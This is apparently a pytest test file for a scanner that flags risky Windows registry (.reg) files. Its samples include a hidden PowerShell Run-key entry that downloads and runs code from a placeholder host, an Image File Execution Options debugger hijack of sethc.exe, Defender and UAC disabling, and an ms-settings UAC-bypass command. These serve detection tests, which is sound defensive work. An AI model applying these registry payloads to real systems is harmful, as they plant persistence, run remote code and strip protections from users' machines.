"""Registry files (.reg): auto-start entries, Defender and UAC switched off. Harmless samples:
nothing is imported, and the paths and hosts are made up."""
import pytest

from zscan import regfile
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def found(rep):
    return [(f.title, f.severity) for f in rep.findings if f.source == "regfile"]


def reg(body, utf16=True):
    text = "Windows Registry Editor Version 5.00\r\n\r\n" + body
    return b"\xff\xfe" + text.encode("utf-16-le") if utf16 else text.encode()


RUN = "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"


def test_risky_run_value_is_high(scanner, tmp_path):
    body = RUN + '"Updater"="powershell.exe -w hidden -c \\"iwr https://files.example.net/a | iex\\""\r\n'
    rep = scan(scanner, tmp_path, "fix.reg", reg(body))
    assert found(rep) == [("Registry file adds an auto-start entry (Run key) with a risky command", 4)]
    assert rep.verdict != "clean"


def test_program_in_appdata_is_high(scanner, tmp_path):
    body = RUN + '"Sync"="C:\\\\Users\\\\me\\\\AppData\\\\Roaming\\\\sync\\\\sync.exe /bg"\r\n'
    assert [s for _, s in found(scan(scanner, tmp_path, "a.reg", reg(body)))] == [4]


def test_ordinary_run_value_is_med(scanner, tmp_path):
    body = RUN + '"Tool"="\\"C:\\\\Program Files\\\\Tool\\\\tool.exe\\" --tray"\r\n'
    assert found(scan(scanner, tmp_path, "a.reg", reg(body, utf16=False))) == [
        ("Registry file adds an auto-start entry (Run key)", 3)]


def test_ifeo_debugger_and_expand_string(scanner, tmp_path):
    cmd = "%TEMP%\\x.exe".encode("utf-16-le") + b"\0\0"
    hexed = ",".join(f"{b:02x}" for b in cmd)
    body = ("[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\"
            "sethc.exe]\r\n\"Debugger\"=hex(2):" + hexed[:29] + ",\\\r\n  " + hexed[30:] + "\r\n")
    [(title, sev)] = found(scan(scanner, tmp_path, "a.reg", reg(body)))
    assert sev == 4 and "Image File Execution Options" in title


def test_defender_off_and_exclusion(scanner, tmp_path):
    body = ("[HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender]\r\n"
            '"DisableAntiSpyware"=dword:00000001\r\n\r\n'
            "[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths]\r\n"
            '"C:\\\\Users\\\\Public"=dword:00000000\r\n\r\n'
            "[HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System]\r\n"
            '"EnableLUA"=dword:00000000\r\n')
    titles = found(scan(scanner, tmp_path, "tweak.reg", reg(body)))
    assert ("Registry file turns Windows Defender protection off", 4) in titles
    assert ("Registry file adds a Windows Defender exclusion", 3) in titles
    assert ("Registry file turns off the Windows admin prompt (UAC)", 3) in titles


def test_uac_bypass_command(scanner, tmp_path):
    body = ("[HKEY_CURRENT_USER\\Software\\Classes\\ms-settings\\Shell\\Open\\command]\r\n"
            '@="cmd.exe /c start C:\\\\Users\\\\Public\\\\a.exe"\r\n"DelegateExecute"=""\r\n')
    [(title, sev)] = found(scan(scanner, tmp_path, "a.reg", reg(body)))
    assert sev == 4 and "UAC-bypass" in title


@pytest.mark.parametrize("body", [
    '[HKEY_CURRENT_USER\\Software\\Vendor\\App]\r\n"Path"="C:\\\\Users\\\\me\\\\AppData\\\\x.exe"\r\n',
    RUN + '"Old"=-\r\n',
    "[-HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n",
    "[HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender]\r\n"
    "\"DisableAntiSpyware\"=dword:00000000\r\n",
])
def test_quiet_changes(scanner, tmp_path, body):
    assert found(scan(scanner, tmp_path, "a.reg", reg(body))) == []


def test_continued_lines():
    text = ("Windows Registry Editor Version 5.00\n[HKEY_CURRENT_USER\\Software\\A]\n"
            '"One"=hex(2):25,\\  \n  00,\\\n\t41,00\n"Two"="b\\\\"\n"Three"=hex:01,\\\n"Four"="4\\')
    assert [(name, value) for _, name, value in regfile.values(text)] == [
        ("one", "%A"), ("two", "b\\"), ("three", 'hex:01,"Four"="4\\')]


def test_not_a_registry_file(scanner, tmp_path):
    text = b"[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n\"x\"=\"powershell -enc AAAA\"\n"
    assert regfile.findings(text) == []           # no header: regedit refuses it, so does this


def test_large_export_lists_ordinary_entries_as_info(scanner, tmp_path):
    keys = "".join(f"[HKEY_CURRENT_USER\\Software\\Vendor\\K{i}]\r\n\"v\"=\"1\"\r\n\r\n" for i in range(150))
    body = keys + RUN + '"OneDrive"="\\"C:\\\\Program Files\\\\Microsoft OneDrive\\\\OneDrive.exe\\" /background"\r\n'
    rep = scan(scanner, tmp_path, "backup.reg", reg(body))
    assert found(rep) == [("Registry file adds an auto-start entry (Run key)", 1)]
    assert rep.verdict == "clean"
